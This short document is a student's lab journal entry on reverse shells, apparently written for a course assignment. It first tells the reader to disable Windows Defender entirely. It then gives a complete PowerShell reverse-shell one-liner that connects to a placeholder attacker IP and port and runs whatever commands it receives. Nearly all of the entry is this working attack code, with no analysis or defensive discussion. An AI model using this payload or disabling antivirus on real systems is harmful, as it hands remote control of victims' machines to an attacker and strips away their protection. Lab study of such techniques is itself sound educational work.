Deliverable 5.  Create a technical journal entry about reverse shells.  Make sure to document all the techniques you used in this lab as well as any reflections on areas you were unclear about or wish to pursue further.  Provide a link to this entry and one to your reflections if covered on another page.  Make sure to document how to turn off or hamstring Windows Defender.  This is best done in powershell.

# Reverse Shells on Windows
In order to get reverse shells working on Windows, you have to go into the Windows Defender settings and disable Windows Defender anti-virus entirely. From there, you can run scripts that would otherwise be blocked by Windows Defender for containing malware. With that said, here is the Powershell example script for a reverse shell:

```powershell
$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```